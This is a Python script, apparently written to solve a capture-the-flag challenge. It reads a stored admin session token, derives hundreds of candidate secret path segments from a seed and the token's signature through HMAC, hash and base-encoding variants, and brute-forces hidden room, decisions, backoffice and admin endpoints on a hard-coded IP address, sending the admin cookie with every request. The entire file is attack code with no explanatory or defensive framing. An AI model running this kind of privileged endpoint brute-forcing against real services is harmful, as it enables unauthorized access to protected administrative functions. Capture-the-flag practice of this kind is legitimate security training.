import hashlib,hmac,base64,time,urllib.request,urllib.error,json
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
claims=json.loads(base64.urlsafe_b64decode(ADMIN.split('.')[1]+'='*(-len(ADMIN.split('.')[1])%4)))
SIG=claims["adm_sig"]
seed="c3602eab160fd903f9649807011390fb"; der="c1798b93011e2dad27b9c43a12a6280d7230075a97f245bb1ceeb3cd34abb537"; email=claims["email"]
vals=set()
for x in [seed, der, SIG, email, hashlib.sha256(seed.encode()).hexdigest(), hashlib.md5(seed.encode()).hexdigest()]:
    vals.add(x)
    for n in [6,8,10,12,16,20,24,32]: vals.add(x[:n])
for a,m in [(seed,"room"),("room",seed),(seed,"decisions"),("decisions",seed),(seed,"backoffice"),("backoffice",seed),(seed,"admin"),("admin",seed),(seed,"adm_sig"),("adm_sig",seed),(der,"room"),("room",der),(der,"decisions"),(der,"backoffice"),(SIG,"room"),(SIG,"decisions")]:
    for h in [hmac.new(a.encode(), m.encode(), hashlib.sha256).hexdigest(), hashlib.sha256((a+":"+m).encode()).hexdigest(), hashlib.sha256((m+":"+a).encode()).hexdigest()]:
        vals.add(h); vals.add(h[:8]); vals.add(h[:16])
vals.add(base64.urlsafe_b64encode(seed.encode()).decode().rstrip("="))
vals.add(base64.b32encode(seed.encode()).decode().lower().rstrip("="))
vals.add(base64.urlsafe_b64encode(bytes.fromhex(seed)).decode().rstrip("="))
vals={v for v in vals if len(v)>=6}
prefixes=["/room/","/api/room/","/decisions/","/api/decisions/","/backoffice/","/api/backoffice/","/api/internal/","/admin/"]
print("vals",len(vals),"total",len(vals)*len(prefixes),flush=True)
def get(p):
    req=urllib.request.Request(B+p, headers={"Cookie":"ct_session="+ADMIN})
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read(200)
    except urllib.error.HTTPError as e: return e.code, e.read(200)
    except Exception as e: return -1, str(e)[:60].encode()
hits=0; n=0
for pre in prefixes:
    for v in sorted(vals):
        st,b=get(pre+v); n+=1
        if st!=404 and b"404 Not Found" not in b and st!=-1:
            print("HIT",st,pre+v,b[:200],flush=True); hits+=1
        time.sleep(0.42)
    print("done",pre,n,flush=True)
print("DONE hits",hits)
